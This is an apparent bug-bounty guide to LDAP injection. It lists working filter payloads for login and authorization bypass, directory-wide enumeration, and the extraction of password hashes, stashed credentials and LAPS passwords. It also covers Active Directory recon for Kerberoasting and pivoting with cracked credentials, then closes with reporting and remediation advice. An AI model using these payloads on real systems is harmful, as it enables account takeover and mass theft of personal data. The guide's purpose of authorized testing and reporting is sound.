# Authentication Bypass, Impact & Reporting

`*` changing a response proves injection; it doesn't score. Triage and bounty value come
from *what the injection achieves in the directory*: logging in without a password,
dumping every user, reading restricted attributes, or flipping an authorization check.
Escalate responsibly and only within scope.

---

## The impact ladder

```
metachar changes response (PoC)
 → enumerate all directory entries (users/emails/phones/titles — mass PII disclosure)
 → read a restricted attribute blind (userPassword hash, mail, description-creds, tokens)
 → AUTHENTICATION BYPASS (log in as the first/an arbitrary user, no password)
 → log in as a privileged / admin DN → ACCOUNT TAKEOVER
 → pivot: dumped/cracked creds reused against VPN, mail, SSO, or hosts behind the same directory
```

Report the **highest demonstrated** rung with a minimal reproducible PoC.

---

## 1. Authentication / bind bypass

The crown jewel. Against a search-then-bind login
`(&(uid=‹user›)(userPassword=‹pass›))`, in rough order of reliability:

```
user = *)(uid=*))(|(uid=*     pass = x     ★ classic always-true → first directory entry
user = *                      pass = *     ★ dual-wildcard if both fields land unescaped
user = admin)(&)              pass = x         empty-AND absolute-true
user = admin)(!(&(1=0         pass = x))       NOT(AND(false)) wrapper (PayloadsAllTheThings)
user = admin)(|(uid=*         pass = x         OR away the password clause → log in AS admin
user = admin)(cn=*))%00       pass = x         NUL-truncate the userPassword clause
```

⚑ **Who do you become?** `*)(uid=*))(|(uid=*` logs you in as whatever entry the directory
returns *first* — frequently a service or admin account high in the tree, but not always.
To target a **specific** privileged user, name them and neutralise only the password
clause (`admin)(|(uid=*`, `admin)(&))%00`). State in the report exactly which identity you
landed as — that drives severity.

⚑ **Verify it's really bypass**, not an error page that merely looks logged-in. Confirm an
authenticated action (load an account page, hit an authz-gated endpoint).

## 2. Authorization / filter / privilege bypass

When LDAP backs an access-control decision
(`(&(uid=me)(memberOf=cn=admins,ou=groups,dc=x))`):

```
me)(memberOf=*                             satisfy membership with any group
me)(|(memberOf=cn=admins,ou=groups,dc=x    OR in the privileged group
me)(!(memberOf=cn=blocked,...              negate a deny-list clause
```
On **AD**, use the matching-rule-in-chain OID to pass through *nested* membership:
```
me)(memberOf:1.2.840.113556.1.4.1941:=cn=Domain Admins,...
```

## 3. Information disclosure / mass enumeration

One wildcard can turn a "find a colleague" box into a full directory export:
```
*                         → (cn=*)                 every person entry
*)(objectClass=person)                               all person objects
*)(mail=*@corp.com                                   harvest every corporate email
*)(sAMAccountName=svc_*                              AD service accounts (recon for spraying/Kerberoast)
```
Impact framing: names, emails, phone numbers, titles, org structure, and service-account
inventory are **PII / recon of real value** — enough for a standalone finding even without
auth bypass. Quantify scope (how many entries, which attributes).

## 4. Restricted-attribute extraction

- **OpenLDAP / 389-DS:** `userPassword` is often a returnable hash (`{SSHA}`,`{MD5}`,`{CRYPT}`)
  — extract in-band or blind (`05`), crack offline, demonstrate reuse.
- **`description` / `info` / `comment`:** admins stash credentials here constantly —
  `*)(description=*pass*`.
- **Tokens / keys** in custom attributes; **`mail`**, **`memberOf`**, **`manager`** for
  org/phishing recon.

## 5. Active-Directory-specific abuse

- **No password read:** `unicodePwd`/hashes are never returned — don't char-walk them.
- **Account-state enumeration** via bitwise `userAccountControl`
  (`:1.2.840.113556.1.4.803:=2` disabled, etc.) → find stale/no-preauth/PASSWD_NOTREQD
  accounts.
- **`servicePrincipalName=*`** → SPN inventory feeding Kerberoasting.
- **`ms-Mcs-AdmPwd`** (LAPS local-admin passwords) if the bound identity's ACL allows —
  high impact.
- **Nested-group authz bypass** via `1.2.840.113556.1.4.1941` (§2).

## 6. Pivoting

A directory usually backs *many* services. Creds dumped/cracked from LDAP injection often
unlock VPN, webmail, SSO/IdP, Jenkins, wikis, and hosts — the directory is the identity
hub. Call out the blast radius: "the same credentials authenticate to ‹list of in-scope
services›". Keep any reuse strictly within authorized scope.

---

## Reporting checklist (what makes triage accept it)

- **Type & context:** search-filter vs DN injection; auth bypass vs enumeration vs blind
  read; the exact parameter/field/header and the request.
- **Vulnerable filter (inferred):** show the template, e.g.
  `(&(uid=‹INPUT›)(userPassword=…))`, and how your payload rewrites it.
- **Minimal PoC:** the single request/URL and the response discriminator (logged-in state,
  the extra rows, or the TRUE/FALSE oracle for blind) — raw request + raw response.
- **Payload + balancing:** the exact string, with parenthesis counting explained, and any
  **WAF/encoding bypass** used (`\2a`, double-encoding, NUL, etc.).
- **Identity obtained** (for bypass): which DN/user you authenticated as, proven by one
  authenticated action.
- **Scope / impact:** number of entries exposed, which attributes, whether the account is
  privileged/cross-tenant, and any credential reuse (named, in-scope, demonstrated safely).
- **Directory fingerprint:** AD vs OpenLDAP/389-DS and why it matters for readable secrets.
- **Remediation:** context-correct escaping via a vetted library
  (`escape_filter_chars`/`escape_dn_chars`, OWASP ESAPI, .NET `AntiXss`), **parameterised/
  assertion-based filters** instead of string concatenation, strict allow-list input
  validation (length + charset), least-privilege bind account, and don't expose raw LDAP
  errors. See the [OWASP LDAP Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html)
  and [ldap.com defence guide](https://ldap.com/2018/05/04/understanding-and-defending-against-ldap-injection-attacks/).

> Demonstrate on your own test account and a single proof entry. Don't dump the full
> directory, don't bind as or modify other users, and throttle blind extraction.
